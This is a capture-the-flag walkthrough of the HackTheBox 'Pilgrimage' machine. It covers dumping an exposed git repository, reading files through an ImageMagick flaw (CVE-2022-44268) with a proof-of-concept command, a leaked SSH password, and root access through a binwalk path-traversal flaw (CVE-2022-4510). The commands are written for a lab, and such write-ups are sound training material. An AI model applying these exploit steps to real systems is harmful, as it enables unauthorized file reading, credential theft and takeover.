---
title: "Hackthebox Pilgrimage Walkthrough"
description: "Hackthebox Pilgrimage Walkthrough"
date: 2026-12-02 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Pilgrimage,Walkthrough,Linux]
image :
    path : /assets/img/pilgrimage/banner.png
---

- Pilgrimage is a Linux Easy Level Machine running an image shrinking web app . an exposed git repository leaks the source and a vulnerable ImageMagick binary , which we abuse to read files off the box and recover a database password for the ssh user . for root we abuse a binwalk flaw in a root cron script that scans uploaded images .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- kicking off with nmap .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Pilgrimage]
└─$ nmap -sC -sV -p- 10.129.8.159 --min-rate=5000 -oN Pilgrimage.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
80/tcp open  http    nginx 1.18.0
|_http-title: Did not follow redirect to http://pilgrimage.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

- just ssh and an nginx site for pilgrimage.htb which is a little image shrinking service . fuzzing the webroot i found that the .git directory is exposed .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Pilgrimage]
└─$ feroxbuster --url http://pilgrimage.htb/ -x .php,.git,.env
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- an exposed .git means i can dump the whole repository and read the application source . git-dumper pulled it all down , including the magick binary the app uses .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Pilgrimage]
└─$ git-dumper http://pilgrimage.htb/.git/ pilgrimage_dump
```

- checking the bundled magick binary showed ImageMagick 7.1.0-49 , which is vulnerable to CVE-2022-44268 . that flaw lets a crafted PNG make ImageMagick embed the contents of an arbitrary local file into the output image when it is processed .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/Pilgrimage/pilgrimage_dump]
└─$ ./magick --version               
Version: ImageMagick 7.1.0-49 beta Q16-HDRI x86_64
```

- so i generated a malicious PNG that reads a target file , uploaded it to the shrinking service , then downloaded the processed result and extracted the hex embedded in it . reading the application source told me the sqlite database lives at /var/db/pilgrimage , so i targeted that and recovered emily's credentials .

```
┌──(kali㉿kali)-[~/…/Pilgrimage/imagemagick-lfi-poc]
└─$ python3 generate.py -f "/var/db/pilgrimage" -o exploit.png
```

```
emily:abigchonkyboi123
```

- those creds let me ssh in as emily and read the user flag .

```
┌──(kali㉿kali)-[~/…/Pilgrimage/imagemagick-lfi-poc]
└─$ ssh emily@10.129.8.159                                    
emily@pilgrimage:~$ cat user.txt 
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- running pspy showed that root is continually running a malwarescan.sh script which uses inotifywait to watch the shrunk upload directory , and whenever a new file lands it runs binwalk on it .

```
2025/12/25 04:01:22 CMD: UID=0     PID=748    | /bin/bash /usr/sbin/malwarescan.sh 
2025/12/25 04:01:22 CMD: UID=0     PID=747    | /usr/bin/inotifywait -m -e create /var/www/pilgrimage.htb/shrunk/ 
```

- the binwalk version on the box is vulnerable to CVE-2022-4510 , a path traversal in its PFS extractor that leads to code execution when it extracts a crafted file . so i built a malicious image with the WalkingPath exploit and dropped it into the watched directory , which triggered binwalk to run my payload as root .

- that gave me a root shell and the final flag .

```
# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
